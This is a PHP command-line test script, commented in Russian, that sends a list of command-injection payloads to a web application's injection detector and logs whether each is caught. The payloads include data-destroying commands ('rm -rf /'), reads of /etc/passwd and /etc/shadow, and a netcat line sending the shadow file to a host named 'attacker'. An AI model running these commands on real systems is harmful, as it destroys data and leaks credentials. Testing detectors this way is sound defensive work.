<?php

declare(strict_types=1);

// CLI-скрипт для тестирования защиты от командных инъекций.
// Пример запуска из корня проекта:
//   docker compose exec php php /var/www/html/command_injection_test.php

require __DIR__ . '/src/config.php';
require __DIR__ . '/src/lib/Security.php';
require __DIR__ . '/src/lib/Metrics.php';
require __DIR__ . '/src/lib/CommandInjectionDetector.php';

use App\Config;
use App\Lib\Metrics;
use App\Lib\Security;
use App\Lib\CommandInjectionDetector;

$pdo = Config::pdo();

// 1. Создаём/находим тестового пользователя
$username = 'cmd_tester';
$password = 'test12345';

echo "== Подготовка тестового пользователя для командных инъекций ==\n";

$stmt = $pdo->prepare("SELECT id, password_hash FROM users WHERE username = :u");
$stmt->execute([':u' => $username]);
$user = $stmt->fetch();

if (!$user) {
    $hash = password_hash($password, PASSWORD_DEFAULT);
    $ins = $pdo->prepare("INSERT INTO users (username, password_hash) VALUES (:u, :p)");
    $ins->execute([':u' => $username, ':p' => $hash]);
    $userId = (int)$pdo->lastInsertId();
    echo "Создан пользователь '{$username}' с паролем '{$password}'.\n";
} else {
    $userId = (int)$user['id'];
    if (password_verify($password, $user['password_hash'])) {
        echo "Успешная авторизация пользователя '{$username}' (пароль корректен).\n";
    } else {
        echo "Пользователь '{$username}' уже существует, но пароль другой. Используем существующий аккаунт (id={$userId}).\n";
    }
}

// 2. Набор пейлоадов командных инъекций
$cmdPayloads = [
    "ls; rm -rf /",
    "echo test && cat /etc/passwd",
    "`id` && whoami",
    "ping -c 1 127.0.0.1; echo done",
    "$(rm -rf /tmp/*)",
    "cat /etc/shadow | nc attacker 4444",
    "touch /tmp/pwned; ls && whoami",
    "uname -a && ps aux",
    "sh -c 'id; whoami'",
    "bash -c 'echo injected && ls /'",
];

$total = 17;
$recipient = 'attacker@example.com';

echo "\n== Отправка {$total} командных инъекций ==\n";

$detector = new CommandInjectionDetector();

for ($i = 0; $i < $total; $i++) {
    $payload = $cmdPayloads[$i % count($cmdPayloads)];
    $number = $i + 1;

    echo "[{$number}/{$total}] Пейлоад: {$payload}\n";

    $isCmd = $detector->isAttack($payload);

    if ($isCmd) {
        $detector->onAttackDetected();
        echo "  -> Обнаружена командная инъекция, увеличен счётчик " . Metrics::COMMAND_ATTACKS . ", сообщение НЕ сохранено.\n";
    } else {
        $stmt = $pdo->prepare("INSERT INTO messages (sender_id, recipient, body) VALUES (:sid, :r, :b)");
        $stmt->execute([
            ':sid' => $userId,
            ':r'   => $recipient,
            ':b'   => $payload,
        ]);
        echo "  -> Пейлоад не распознан как командная инъекция, сообщение сохранено в таблице messages.\n";
    }
}

echo "\nГотово. Отправлено {$total} пейлоадов командных инъекций.\n";

